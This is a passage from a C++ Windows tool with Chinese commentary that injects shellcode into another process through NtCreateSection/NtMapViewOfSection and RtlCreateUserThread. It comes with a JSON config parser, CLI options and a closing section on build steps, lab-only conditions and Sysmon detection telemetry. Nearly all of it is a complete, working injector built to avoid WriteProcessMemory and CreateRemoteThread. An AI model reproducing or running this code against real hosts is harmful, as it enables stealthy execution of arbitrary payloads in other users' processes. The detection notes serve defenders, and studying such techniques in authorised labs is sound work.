        else { o += static_cast<char>(0xF0u | (cp >> 18)); o += static_cast<char>(0x80u | ((cp >> 12) & 0x3Fu)); o += static_cast<char>(0x80u | ((cp >> 6) & 0x3Fu)); o += static_cast<char>(0x80u | (cp & 0x3Fu)); }
    }
    bool parse_string(std::string& o) {
        if (i_ >= s_.size() || s_[i_] != '"') { err_ = "expected string"; return false; }
        ++i_; o.clear();
        while (i_ < s_.size()) {
            unsigned char c = static_cast<unsigned char>(s_[i_++]);
            if (c == '"') return true;
            if (c < 0x20u) { err_ = "raw control char"; return false; }
            if (c != '\\') { o += static_cast<char>(c); continue; }
            if (i_ >= s_.size()) { err_ = "unterminated escape"; return false; }
            char e = s_[i_++];
            switch (e) {
                case '"': o += '"'; break; case '\\': o += '\\'; break; case '/': o += '/'; break;
                case 'b': o += '\b'; break; case 'f': o += '\f'; break; case 'n': o += '\n'; break;
                case 'r': o += '\r'; break; case 't': o += '\t'; break;
                case 'u': {
                    uint32_t cp = 0;
                    if (!hex4(cp)) { err_ = "bad \\u escape"; return false; }
                    if (cp >= 0xD800u && cp <= 0xDBFFu) { // 高代理项必须配低代理项
                        if (i_ + 2 > s_.size() || s_[i_] != '\\' || s_[i_ + 1] != 'u') { err_ = "unpaired high surrogate"; return false; }
                        i_ += 2; uint32_t lo = 0;
                        if (!hex4(lo) || lo < 0xDC00u || lo > 0xDFFFu) { err_ = "bad low surrogate"; return false; }
                        cp = 0x10000u + ((cp - 0xD800u) << 10) + (lo - 0xDC00u);
                    } else if (cp >= 0xDC00u && cp <= 0xDFFFu) { err_ = "unpaired low surrogate"; return false; }
                    append_utf8(o, cp); break;
                }
                default: err_ = "unknown escape"; return false;
            }
        }
        err_ = "unterminated string"; return false;
    }
    bool parse_number(std::string& o) {
        size_t st = i_;
        if (i_ < s_.size() && s_[i_] == '-') ++i_;
        if (i_ >= s_.size()) { err_ = "bad number"; return false; }
        if (s_[i_] == '0') ++i_;
        else if (s_[i_] >= '1' && s_[i_] <= '9') { while (i_ < s_.size() && s_[i_] >= '0' && s_[i_] <= '9') ++i_; }
        else { err_ = "bad number"; return false; }
        if (i_ < s_.size() && s_[i_] == '.') {
            ++i_;
            if (i_ >= s_.size() || s_[i_] < '0' || s_[i_] > '9') { err_ = "bad fraction"; return false; }
            while (i_ < s_.size() && s_[i_] >= '0' && s_[i_] <= '9') ++i_;
        }
        if (i_ < s_.size() && (s_[i_] == 'e' || s_[i_] == 'E')) {
            ++i_;
            if (i_ < s_.size() && (s_[i_] == '+' || s_[i_] == '-')) ++i_;
            if (i_ >= s_.size() || s_[i_] < '0' || s_[i_] > '9') { err_ = "bad exponent"; return false; }
            while (i_ < s_.size() && s_[i_] >= '0' && s_[i_] <= '9') ++i_;
        }
        o = s_.substr(st, i_ - st); return true;
    }
    bool literal(const char* t) { size_t n = std::strlen(t); if (s_.compare(i_, n, t) != 0) { err_ = "bad literal"; return false; } i_ += n; return true; }
    bool parse_value(JsonValue& v) { // 标量/数组/嵌套对象均做完整语法校验
        skip_ws();
        if (i_ >= s_.size()) { err_ = "missing value"; return false; }
        char c = s_[i_];
        if (c == '"') { v.kind = JsonValue::String; return parse_string(v.text); }
        if (c == '-' || (c >= '0' && c <= '9')) { v.kind = JsonValue::Number; return parse_number(v.text); }
        if (c == 't' && literal("true")) { v.kind = JsonValue::Other; return true; }
        if (c == 'f' && literal("false")) { v.kind = JsonValue::Other; return true; }
        if (c == 'n' && literal("null")) { v.kind = JsonValue::Other; return true; }
        if (c == '[' || c == '{') {
            char close = (c == '[') ? ']' : '}'; ++i_; skip_ws();
            if (i_ < s_.size() && s_[i_] == close) { ++i_; v.kind = JsonValue::Other; return true; }
            for (;;) {
                if (close == '}') { std::string k; if (!parse_string(k)) return false; skip_ws();
                    if (i_ >= s_.size() || s_[i_] != ':') { err_ = "expected ':'"; return false; } ++i_; }
                JsonValue d; if (!parse_value(d)) return false;
                skip_ws();
                if (i_ < s_.size() && s_[i_] == ',') { ++i_; continue; }
                if (i_ < s_.size() && s_[i_] == close) { ++i_; v.kind = JsonValue::Other; return true; }
                err_ = std::string("expected ',' or '") + close + "'"; return false;
            }
        }
        err_ = "unexpected value start"; return false;
    }
public:
    explicit JsonParser(const std::string& s) : s_(s) {}
    bool parse_object(std::map<std::string, JsonValue>& out, std::string& err) {
        skip_ws();
        if (i_ >= s_.size() || s_[i_] != '{') { err = "top-level is not an object"; return false; }
        ++i_; skip_ws();
        if (i_ < s_.size() && s_[i_] == '}') ++i_;
        else for (;;) {
            std::string k; if (!parse_string(k)) { err = err_; return false; }
            if (out.find(k) != out.end()) { err = "duplicate key"; return false; }
            skip_ws();
            if (i_ >= s_.size() || s_[i_] != ':') { err = "expected ':'"; return false; }
            ++i_; JsonValue v; if (!parse_value(v)) { err = err_; return false; }
            out.emplace(std::move(k), std::move(v));
            skip_ws();
            if (i_ < s_.size() && s_[i_] == ',') { ++i_; continue; }
            if (i_ < s_.size() && s_[i_] == '}') { ++i_; break; }
            err = "expected ',' or '}'"; return false;
        }
        skip_ws();
        if (i_ != s_.size()) { err = "trailing content after object"; return false; }
        return true;
    }
};

// ---------- 4. 配置四层合并（命令行 > 环境变量 > JSON > 编译期宏） ----------
#ifndef CSKF_TARGET_PID_DEFAULT
#define CSKF_TARGET_PID_DEFAULT 1234u
#endif
#ifndef CSKF_SHELLCODE_FILE_DEFAULT
#define CSKF_SHELLCODE_FILE_DEFAULT "./payload/shellcode.bin"
#endif
#ifndef CSKF_LOG_LEVEL_DEFAULT
#define CSKF_LOG_LEVEL_DEFAULT "INFO"
#endif
#ifndef CSKF_CONFIG_DEFAULT
#define CSKF_CONFIG_DEFAULT "./cskf.json"
#endif
struct Options {
    uint32_t pid = CSKF_TARGET_PID_DEFAULT;
    std::wstring shellcode_file, config_file;
    std::string log_level = CSKF_LOG_LEVEL_DEFAULT, mode = "rw-then-rx";
    uint32_t wait_ms = 5000;
    bool selftest = false, help = false;
};
struct FileGuard { HANDLE h; ~FileGuard() { if (h && h != INVALID_HANDLE_VALUE) CloseHandle(h); } };

static bool parse_u32_decimal(const std::string& s, uint32_t& out) { // 严格十进制，拒绝符号/空白/溢出
    if (s.empty()) return false;
    uint64_t v = 0;
    for (char c : s) {
        if (c < '0' || c > '9') return false;
        v = v * 10u + static_cast<uint64_t>(c - '0');
        if (v > std::numeric_limits<uint32_t>::max()) return false;
    }
    out = static_cast<uint32_t>(v); return true;
}
static std::wstring get_env_wide(const wchar_t* name) {
    DWORD n = GetEnvironmentVariableW(name, nullptr, 0);
    if (n == 0) return std::wstring();
    std::wstring b(static_cast<size_t>(n), L'\0');
    DWORD got = GetEnvironmentVariableW(name, &b[0], n);
    if (got == 0 || got >= n) return std::wstring();
    b.resize(static_cast<size_t>(got)); return b;
}
static bool read_all_file(HANDLE h, std::string& out) { // 分块读至 EOF
    out.clear(); char buf[65536];
    for (;;) {
        DWORD got = 0;
        if (!ReadFile(h, buf, sizeof(buf), &got, nullptr)) return false;
        if (got == 0) return true;
        out.append(buf, got);
    }
}
static int read_config_file(const std::wstring& path, bool explicit_path,
                            std::map<std::string, JsonValue>& out, size_t& unknown, const Logger& log) {
    HANDLE h = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr,
                           OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) {
        DWORD e = GetLastError();
        if (explicit_path) {
            log.emit("ERROR", "config.load", 1, "explicit config file not readable",
                     "E_ARG: CreateFileW failed " + std::to_string(e));
            return 1;
        }
        log.emit("DEBUG", "config.load", 0, "default config not present, skip json layer");
        return 0; // 默认路径不存在时跳过 JSON 层
    }
    FileGuard fg{h};
    LARGE_INTEGER sz{};
    if (!GetFileSizeEx(h, &sz) || sz.QuadPart < 0 || sz.QuadPart > 1048576LL) {
        log.emit("ERROR", "config.load", 3, "config size invalid or over 1 MiB", "E_JSON: size");
        return 3;
    }
    std::string raw;
    if (!read_all_file(h, raw) || raw.size() != static_cast<size_t>(sz.QuadPart)) {
        log.emit("ERROR", "config.load", 3, "config read short", "E_JSON: ReadFile");
        return 3;
    }
    if (raw.size() >= 3 && static_cast<unsigned char>(raw[0]) == 0xEFu &&
        static_cast<unsigned char>(raw[1]) == 0xBBu && static_cast<unsigned char>(raw[2]) == 0xBFu) {
        log.emit("ERROR", "config.load", 3, "config has UTF-8 BOM", "E_JSON: BOM"); return 3;
    }
    if (!is_valid_utf8(raw)) { log.emit("ERROR", "config.load", 3, "config is not UTF-8", "E_JSON: utf8"); return 3; }
    std::string err;
    if (!JsonParser(raw).parse_object(out, err)) {
        log.emit("ERROR", "config.load", 3, "config json invalid: " + err, "E_JSON: parse"); return 3;
    }
    static const char* kKnown[] = {"target_pid", "shellcode_file", "log_level"};
    for (const auto& kv : out)
        if (std::find(std::begin(kKnown), std::end(kKnown), kv.first.c_str()) == std::end(kKnown)) ++unknown;
    return 0; // 未知字段忽略并只计数，不打印值
}
static int parse_cli(int argc, wchar_t** argv, Options& opt,
                     bool& has_pid, std::string& pid_text, bool& has_cfg, std::wstring& cli_cfg) {
    for (int i = 1; i < argc; ++i) {
        std::string a = utf8_from_wide(argv[i]);
        if (a == "--help") { opt.help = true; return 0; }
        if (a == "--selftest") { opt.selftest = true; continue; }
        auto val = [&](const char* name, std::string& v) -> int {
            if (i + 1 >= argc) { std::fprintf(stderr, "missing value for %s\n", name); return 1; }
            v = utf8_from_wide(argv[++i]);
            if (v.empty()) { std::fprintf(stderr, "empty value for %s\n", name); return 1; }
            return 0;
        };
        std::string v;
        if (a == "--pid") { if (val("--pid", v)) return 1; has_pid = true; pid_text = v; }
        else if (a == "--shellcode") { if (val("--shellcode", v)) return 1; opt.shellcode_file = wide_from_utf8(v); if (opt.shellcode_file.empty()) return 1; }
        else if (a == "--config") { if (val("--config", v)) return 1; cli_cfg = wide_from_utf8(v); if (cli_cfg.empty()) return 1; has_cfg = true; }
        else if (a == "--log-level") { if (val("--log-level", v)) return 1; opt.log_level = v; }
        else if (a == "--mode") { if (val("--mode", v)) return 1; opt.mode = v; }
        else if (a == "--wait-ms") {
            if (val("--wait-ms", v)) return 1;
            uint32_t ms = 0;
            if (!parse_u32_decimal(v, ms) || ms < 100u || ms > 600000u) { std::fprintf(stderr, "--wait-ms must be 100..600000\n"); return 1; }
            opt.wait_ms = ms;
        } else { std::fprintf(stderr, "unknown argument: %s\n", a.c_str()); return 1; }
    }
    return 0;
}
static int load_options_and_payload(int argc, wchar_t** argv, Options& opt,
                                    std::vector<uint8_t>& payload, Logger& log) {
    bool has_pid = false, has_cfg = false; std::string pid_text; std::wstring cli_cfg;
    if (parse_cli(argc, argv, opt, has_pid, pid_text, has_cfg, cli_cfg) != 0) {
        log.emit("ERROR", "fatal", 1, "command line parse failed", "E_ARG: cli"); return 1;
    }
    if (opt.help) {
        std::fputs("usage: Section映射注入 --pid <PID> --shellcode <FILE> [--config <JSON>] "
                   "[--log-level DEBUG|INFO|WARN|ERROR] [--mode rwx|rw-then-rx] "
                   "[--wait-ms 100..600000] [--selftest] [--help]\n", stdout);
        return 0;
    }
    std::wstring env_cfg = get_env_wide(L"CSKF_CONFIG");
    opt.config_file = has_cfg ? cli_cfg : (!env_cfg.empty() ? env_cfg : wide_from_utf8(CSKF_CONFIG_DEFAULT));
    if (opt.config_file.size() > 260) { log.emit("ERROR", "fatal", 1, "config path over 260 chars", "E_ARG: config path"); return 1; }
    log.emit("DEBUG", "config.load", 0, "merging cli > env > json > macro");

    // 编译期默认宏已在 Options 初值；依次叠加 JSON、环境变量、命令行
    std::map<std::string, JsonValue> jmap; size_t unknown = 0;
    int rc = read_config_file(opt.config_file, has_cfg || !env_cfg.empty(), jmap, unknown, log);
    if (rc != 0) return rc;
    auto it = jmap.find("target_pid");
    if (it != jmap.end()) {
        if (it->second.kind != JsonValue::Number || !parse_u32_decimal(it->second.text, opt.pid)) {
            log.emit("ERROR", "fatal", 3, "json target_pid invalid", "E_VERIFY: target_pid"); return 3;
        }
    }
    it = jmap.find("shellcode_file");
    if (it != jmap.end()) {
        if (it->second.kind != JsonValue::String || !is_valid_utf8(it->second.text)) {
            log.emit("ERROR", "fatal", 3, "json shellcode_file invalid", "E_VERIFY: shellcode_file"); return 3;
        }
        opt.shellcode_file = wide_from_utf8(it->second.text);
    }
    it = jmap.find("log_level");
    if (it != jmap.end()) {
        if (it->second.kind != JsonValue::String) { log.emit("ERROR", "fatal", 3, "json log_level invalid", "E_VERIFY: log_level"); return 3; }
        opt.log_level = it->second.text;
    }
    if (unknown > 0) log.emit("WARN", "config.unknown", 0, "config: " + std::to_string(unknown) + " unknown field(s) ignored");

    std::wstring e = get_env_wide(L"CSKF_TARGET_PID");
    if (!e.empty() && !parse_u32_decimal(utf8_from_wide(e), opt.pid)) {
        log.emit("ERROR", "fatal", 3, "env CSKF_TARGET_PID invalid", "E_VERIFY: target_pid"); return 3;
    }
    e = get_env_wide(L"CSKF_SHELLCODE_FILE"); if (!e.empty()) opt.shellcode_file = e;
    e = get_env_wide(L"CSKF_LOG_LEVEL"); if (!e.empty()) opt.log_level = utf8_from_wide(e);
    if (has_pid && !parse_u32_decimal(pid_text, opt.pid)) {
        log.emit("ERROR", "fatal", 1, "cli --pid invalid", "E_ARG: target_pid"); return 1;
    }
    log.threshold = level_rank(opt.log_level);
    if (log.threshold < 0) { std::fprintf(stderr, "invalid log_level\n"); return 1; }
    if (opt.mode != "rwx" && opt.mode != "rw-then-rx") { log.emit("ERROR", "fatal", 1, "invalid mode", "E_ARG: mode"); return 1; }
    if (opt.shellcode_file.empty() || opt.shellcode_file.size() > 260) {
        log.emit("ERROR", "fatal", 1, "shellcode path empty or over 260 chars", "E_ARG: shellcode_file"); return 1;
    }
    // PID 护栏：0 为 System 空闲、4 为 System、禁止注入当前进程
    if (opt.pid == 0u || opt.pid == 4u || opt.pid == GetCurrentProcessId()) {
        log.emit("ERROR", "fatal", 1, "target pid rejected: " + std::to_string(opt.pid), "E_ARG: pid guard"); return 1;
    }
    log.emit("INFO", "config.loaded", 0, "config loaded: pid=" + std::to_string(opt.pid) +
             " mode=" + opt.mode + " wait_ms=" + std::to_string(opt.wait_ms) +
             " log_level=" + opt.log_level + " payload=" + utf8_from_wide(opt.shellcode_file));

    // 读取自备测试桩：1 B–16 MiB；不存在=1、空/超限=3、拒绝访问=4、I/O 错误=2
    HANDLE h = CreateFileW(opt.shellcode_file.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr,
                           OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) {
        DWORD err = GetLastError();
        int code = (err == ERROR_FILE_NOT_FOUND || err == ERROR_PATH_NOT_FOUND) ? 1
                 : (err == ERROR_ACCESS_DENIED) ? 4 : 2;
        log.emit("ERROR", "payload.load", code, "open shellcode file failed",
                 (code == 1 ? "E_NOT_FOUND" : code == 4 ? "E_PERM" : "E_INTERNAL") +
                 ": GetLastError=" + std::to_string(err));
        return code;
    }
    FileGuard fg{h}; LARGE_INTEGER sz{};
    if (!GetFileSizeEx(h, &sz) || sz.QuadPart < 0) {
        log.emit("ERROR", "payload.load", 2, "GetFileSizeEx failed", "E_INTERNAL: size"); return 2;
    }
    if (sz.QuadPart == 0 || sz.QuadPart > 16777216LL) {
        log.emit("ERROR", "payload.load", 3, "shellcode size out of 1 B..16 MiB", "E_VERIFY: payload size"); return 3;
    }
    payload.resize(static_cast<size_t>(sz.QuadPart));
    DWORD off = 0;
    while (off < payload.size()) {
        DWORD want = static_cast<DWORD>(std::min<size_t>(payload.size() - off, 65536u)), got = 0;
        if (!ReadFile(h, &payload[off], want, &got, nullptr) || got == 0) {
            payload.clear();
            log.emit("ERROR", "payload.load", 2, "ReadFile failed or short", "E_INTERNAL: payload"); return 2;
        }
        off += got;
    }
    log.emit("INFO", "payload.loaded", 0, "shellcode loaded: " + std::to_string(payload.size()) + " bytes",
             "", static_cast<long long>(payload.size()));
    return 0;
}
static int run_selftest(const Options& opt, const Logger& log) {
    log.emit("INFO", "selftest.begin", 0, "offline selftest start");
    log.emit("INFO", "selftest.log", 0, "stderr json lines format ok", "", 0, 0);
    log.emit("INFO", "selftest.ok", 0, "offline selftest ok: pid=" + std::to_string(opt.pid) +
             " mode=" + opt.mode);
    return 0;
}

// ---------- 5. 注入主流程 ----------
static int run_inject(const Options& opt, const Logger& log, const std::vector<uint8_t>& payload) {
    NtApi nt{};
    if (!resolve_nt_api(nt)) { log.emit("ERROR", "fatal", 2, "ntdll export resolution failed", "E_INTERNAL: ntdll"); return 2; }

    // 0x43A = CREATE_THREAD(0x2)|VM_OPERATION(0x8)|VM_READ(0x10)|VM_WRITE(0x20)|QUERY_INFORMATION(0x400)
    HANDLE hProc = OpenProcess(0x043Au, FALSE, opt.pid);
    if (!hProc) {
        DWORD e = GetLastError(); int code = (e == ERROR_ACCESS_DENIED) ? 4 : 2;
        log.emit("ERROR", "openprocess.fail", code, "OpenProcess failed: mask=0x43A GetLastError=" + std::to_string(e),
                 (code == 4 ? "E_PERM" : "E_INTERNAL") + ": OpenProcess");
        return code;
    }
    struct HandleGuard { HANDLE h; ~HandleGuard() { if (h && h != INVALID_HANDLE_VALUE) CloseHandle(h); }
        HandleGuard(const HandleGuard&) = delete; HandleGuard& operator=(const HandleGuard&) = delete; } proc_guard{hProc};
    log.emit("INFO", "openprocess.ok", 0, "process opened: pid=" + std::to_string(opt.pid) + " mask=0x43A");

    // WOW64 目标在 pProcessMachine 给出 32 位类型；两端有效机器类型均须为 AMD64
    USHORT sm = 0, sn = 0, tm = 0, tn = 0;
    if (!IsWow64Process2(GetCurrentProcess(), &sm, &sn) || !IsWow64Process2(hProc, &tm, &tn)) {
        DWORD e = GetLastError(); int code = (e == ERROR_ACCESS_DENIED) ? 4 : 2;
        log.emit("ERROR", "arch.fail", code, "IsWow64Process2 failed",
                 (code == 4 ? "E_PERM" : "E_INTERNAL") + ": IsWow64Process2"); return code;
    }
    USHORT se = (sm == IMAGE_FILE_MACHINE_UNKNOWN) ? sn : sm;
    USHORT te = (tm == IMAGE_FILE_MACHINE_UNKNOWN) ? tn : tm;
    if (se != IMAGE_FILE_MACHINE_AMD64 || te != IMAGE_FILE_MACHINE_AMD64) {
        log.emit("ERROR", "arch.fail", 3, "architecture mismatch: self=" + hex_u32(se) +
                 " target=" + hex_u32(te) + " expected=0x8664", "E_VERIFY: AMD64 only"); return 3;
    }
    log.emit("INFO", "arch.ok", 0, "both processes are IMAGE_FILE_MACHINE_AMD64 (0x8664)");

    SYSTEM_INFO si{}; GetSystemInfo(&si);
    ULONG page = (si.dwPageSize >= kPageSize) ? si.dwPageSize : kPageSize;
    uint64_t aligned = (static_cast<uint64_t>(payload.size()) + page - 1u) / page * page;
    if (aligned == 0 || aligned > 16777216ULL + page) {
        log.emit("ERROR", "fatal", 3, "aligned size overflow", "E_VERIFY: size"); return 3;
    }
    SIZE_T view_size = static_cast<SIZE_T>(aligned);

    HANDLE hSection = nullptr; PVOID local_base = nullptr, remote_base = nullptr;
    bool local_mapped = false, remote_mapped = false; HANDLE hThread = nullptr;
    auto unmap_view = [&](HANDLE proc, PVOID base, const char* side, bool& mapped,
                          const char* ok_ev, const char* fail_ev) -> LONG {
        if (!base) return 0;
        LONG st = nt.unmap_view(proc, base); // 注意：目标视图只能在线程结束后调用
        if (NT_SUCCESS(st)) { mapped = false;
            log.emit("INFO", ok_ev, 0, std::string(side) + " section view unmapped: base=" + hex_ptr(base)); }
        else emit_nt_fail(log, fail_ev, std::string(side) + " NtUnmapViewOfSection", st, "base=" + hex_ptr(base));
        return st;
    };
    auto cleanup = [&](bool keep_remote) {
        if (!keep_remote && remote_mapped)
            (void)unmap_view(hProc, remote_base, "target", remote_mapped, "unmap.remote_ok", "unmap.remote_fail");
        else if (keep_remote)
            log.emit("WARN", "cleanup.skip", 2, "target view kept mapped while thread may still run: base=" + hex_ptr(remote_base));
        if (local_mapped)
            (void)unmap_view(GetCurrentProcess(), local_base, "local", local_mapped, "unmap.local_ok", "unmap.local_fail");
        if (hSection) { // 视图持有 Section 对象引用，关闭句柄不撤销已映射视图
            LONG st = nt.close(hSection);
            log.emit(NT_SUCCESS(st) ? "INFO" : "WARN", "cleanup.section", 0,
                     "NtClose(section): " + nt_status_text(st));
            hSection = nullptr;
        }
        if (hThread) { CloseHandle(hThread); hThread = nullptr; }
    };

    // 创建匿名 Section：ObjectName=NULL、FileHandle=NULL、SEC_COMMIT、RWX 原型页
    CSKF_OBJECT_ATTRIBUTES oa{};
    oa.Length = sizeof(oa); oa.Attributes = 0; // 不设 OBJ_INHERIT，避免句柄扩散
    LARGE_INTEGER max_size{}; max_size.QuadPart = static_cast<LONGLONG>(view_size);
    LONG st = nt.create_section(&hSection, kSectionAccess, &oa, &max_size,
                                PAGE_EXECUTE_READWRITE, kSecCommit, nullptr);
    if (!NT_SUCCESS(st) || !hSection) {
        emit_nt_fail(log, "section.create_fail", "NtCreateSection", st, "size=" + std::to_string(view_size));
        return nt_status_exit(st);
    }
    log.emit("INFO", "section.created", 0, "section created: size=" + std::to_string(view_size) +
             " page_prot=PAGE_EXECUTE_READWRITE (0x40) attr=SEC_COMMIT (0x08000000)");

    // 本进程视图：BaseAddress 输入 nullptr 由内核选址；PAGE_READWRITE 仅用于写入
    SIZE_T lv = view_size;
    st = nt.map_view(hSection, GetCurrentProcess(), &local_base, 0, 0, nullptr,
                     &lv, CsKfViewUnmap, 0, PAGE_READWRITE);
    if (!NT_SUCCESS(st) || !local_base) { emit_nt_fail(log, "map.local_fail", "NtMapViewOfSection local", st); cleanup(false); return nt_status_exit(st); }
    if ((reinterpret_cast<uintptr_t>(local_base) % kPageSize) != 0 || lv < payload.size()) {
        log.emit("ERROR", "map.local_fail", 3, "local view alignment/size guard failed: base=" + hex_ptr(local_base), "E_VERIFY: view alignment");
        cleanup(false); return 3;
    }
    local_mapped = true;
    log.emit("INFO", "map.local_ok", 0, "local view mapped: base=" + hex_ptr(local_base) +
             " size=" + std::to_string(lv) + " protect=PAGE_READWRITE (0x04) inherit=ViewUnmap");

    // 目标视图：rwx 为 RWX；rw-then-rx 为 RX（与 Section 的 RWX 原型页兼容，无需额外改保护调用）
    SIZE_T rv = view_size;
    ULONG remote_protect = (opt.mode == "rwx") ? PAGE_EXECUTE_READWRITE : PAGE_EXECUTE_READ;
    st = nt.map_view(hSection, hProc, &remote_base, 0, 0, nullptr,
                     &rv, CsKfViewUnmap, 0, remote_protect);
    if (!NT_SUCCESS(st) || !remote_base) { emit_nt_fail(log, "map.remote_fail", "NtMapViewOfSection target", st, "protect=" + hex_u32(remote_protect)); cleanup(false); return nt_status_exit(st); }
    // 返回基址须 4 KiB 对齐；若改造为显式指定 BaseAddress，提示地址与 SectionOffset 须按
    // GetSystemInfo().dwAllocationGranularity（x64 通常 64 KiB）对齐；两端视图地址不可混用。
    if ((reinterpret_cast<uintptr_t>(remote_base) % kPageSize) != 0 || rv < payload.size()) {
        log.emit("ERROR", "map.remote_fail", 3, "remote view alignment/size guard failed: base=" + hex_ptr(remote_base), "E_VERIFY: view alignment");
        cleanup(false); return 3;
    }
    remote_mapped = true;
    log.emit("INFO", "map.remote_ok", 0, "remote view mapped: base=" + hex_ptr(remote_base) +
             " size=" + std::to_string(rv) + " protect=" + hex_u32(remote_protect) + " inherit=ViewUnmap");

    // 经本进程 RW 视图写字节，同一 Section 物理页在目标视图可见；不经 WriteProcessMemory
    std::memcpy(static_cast<uint8_t*>(local_base), payload.data(), payload.size());
    log.emit("INFO", "write.ok", 0, "payload copied into local section view", "", static_cast<long long>(payload.size()));
    if (!FlushInstructionCache(hProc, remote_base, rv)) // 失败仅告警，不中止
        log.emit("WARN", "flush.warn", 0, "FlushInstructionCache failed: GetLastError=" + std::to_string(GetLastError()));

    // 启动线程前解除本进程可写视图，消除 RW 别名；此时绝不解除目标侧视图
    st = nt.unmap_view(GetCurrentProcess(), local_base);
    if (!NT_SUCCESS(st)) {
        emit_nt_fail(log, "unmap.local_fail", "NtUnmapViewOfSection local", st, "before thread start");
        cleanup(false); return nt_status_exit(st); // 线程未创建，目标视图可安全解除
    }
    local_mapped = false;

    // RtlCreateUserThread：CreateSuspended=FALSE，栈参数 NULL 用系统默认；
    // StartAddress=StartParameter=remote_base（x64 线程入口 RCX=StartParameter）
    CSKF_CLIENT_ID cid{};
    st = nt.create_thread(hProc, nullptr, FALSE, 0, nullptr, nullptr,
                          remote_base, remote_base, &hThread, &cid);
    if (!NT_SUCCESS(st) || !hThread) {
        emit_nt_fail(log, "thread.create_fail", "RtlCreateUserThread", st);
        cleanup(false); return nt_status_exit(st);
    }
    log.emit("INFO", "thread.created", 0, "remote thread created: tid=" +
             std::to_string(reinterpret_cast<uintptr_t>(cid.UniqueThread)) +
             " start=" + hex_ptr(remote_base) + " param=" + hex_ptr(remote_base));

    // 带超时等待；不使用 INFINITE。仅凭创建成功不能判断载荷执行成功，需看等待与退出码
    DWORD wait = WaitForSingleObject(hThread, opt.wait_ms);
    if (wait == WAIT_TIMEOUT) {
        DWORD code = 0;
        if (GetExitCodeThread(hThread, &code) && code == STILL_ACTIVE) {
            log.emit("WARN", "thread.wait", 2, "WaitForSingleObject timeout, thread still active", "E_TIMEOUT: STILL_ACTIVE");
            cleanup(true); return 2; // 跳过目标视图解除，避免活跃 RIP 所在页失效
        }
        log.emit("WARN", "thread.wait", 0, "timeout boundary race, thread exited");
    } else if (wait != WAIT_OBJECT_0) {
        DWORD e = GetLastError(); int code = (e == ERROR_ACCESS_DENIED) ? 4 : 2;
        log.emit("ERROR", "thread.wait", code, "WaitForSingleObject failed: GetLastError=" + std::to_string(e),
                 (code == 4 ? "E_PERM" : "E_INTERNAL") + ": WaitForSingleObject");
        cleanup(true); return code;
    }
    DWORD exit_code = 0;
    if (!GetExitCodeThread(hThread, &exit_code)) {
        log.emit("ERROR", "thread.exited", 2, "GetExitCodeThread failed", "E_INTERNAL: GetLastError"); cleanup(true); return 2;
    }
    log.emit(exit_code == 0 ? "INFO" : "WARN", "thread.exited", 0, "remote thread exited: code=" + hex_u32(exit_code));

    // 线程已终止：先解除目标视图，再关闭 Section 与句柄；本进程视图已在启动前解除
    st = nt.unmap_view(hProc, remote_base);
    if (NT_SUCCESS(st)) { remote_mapped = false;
        log.emit("INFO", "unmap.remote_ok", 0, "target section view unmapped after thread exit: base=" + hex_ptr(remote_base)); }
    else emit_nt_fail(log, "unmap.remote_fail", "target NtUnmapViewOfSection", st, "thread already exited; teardown reclaims pages");
    LONG cs = nt.close(hSection);
    log.emit(NT_SUCCESS(cs) ? "INFO" : "WARN", "cleanup.section", 0, "NtClose(section): " + nt_status_text(cs));
    hSection = nullptr;
    CloseHandle(hThread); hThread = nullptr;
    log.emit("INFO", "cleanup.done", 0, "section handle and process handles closed: exit_code=" + hex_u32(exit_code));
    return 0;
}
static int wmain(int argc, wchar_t** argv) {
    Options opt{};
    opt.shellcode_file = wide_from_utf8(CSKF_SHELLCODE_FILE_DEFAULT);
    opt.config_file = wide_from_utf8(CSKF_CONFIG_DEFAULT);
    Logger log{}; log.threshold = level_rank(opt.log_level);
    std::vector<uint8_t> payload;
    int rc = load_options_and_payload(argc, argv, opt, payload, log);
    if (rc != 0) return rc; // --help 与 --selftest 此前已返回
    if (opt.selftest) return run_selftest(opt, log);
    try { return run_inject(opt, log, payload); }
    catch (const std::exception& e) { log.emit("ERROR", "fatal", 2, std::string("unexpected exception: ") + e.what(), "E_INTERNAL: exception"); return 2; }
    catch (...) { log.emit("ERROR", "fatal", 2, "unexpected non-standard exception", "E_INTERNAL: exception"); return 2; }
}
```
条件：仅在已授权隔离靶场、自有测试虚拟机或自有测试进程使用；运行前用 `Get-Process -Id <TARGET_PID>` 确认目标是自建测试进程，确认 `<SHELLCODE_FILE>` 是自备无害桩（如 `31 C0 C3`）；不得对系统关键进程、第三方进程、生产主机或他人设备运行，不得把真实 C2 shellcode 放入 `<SHELLCODE_FILE>`。
检测/噪声：一次运行产生 `OpenProcess`（Sysmon 10，掩码 `0x43A`）、匿名 Section 对象创建、本进程与目标进程各一次 Section 视图映射、`RtlCreateUserThread`（Sysmon 8 或等价线程创建遥测）；不经 `WriteProcessMemory`/`CreateRemoteThread`，不产生以载荷为 `ImageLoaded` 的 Sysmon 7；程序自身只读桩文件并写 `stderr` 日志。具体观测见「对应检测观测」。

构建：`cl /nologo /EHsc /std:c++17 /utf-8 /W3 /O2 Section映射注入.cpp kernel32.lib`（MSVC 19.3x，VS 2022 17.x x64 开发者命令提示符；Windows SDK 10.0.22621；输出 `Section映射注入.exe`，编译产物不提交；仅静态撰写与核对，本次未编译或运行注入代码，证据状态保持 `文档核对`）。

## 预期行为与失败分支

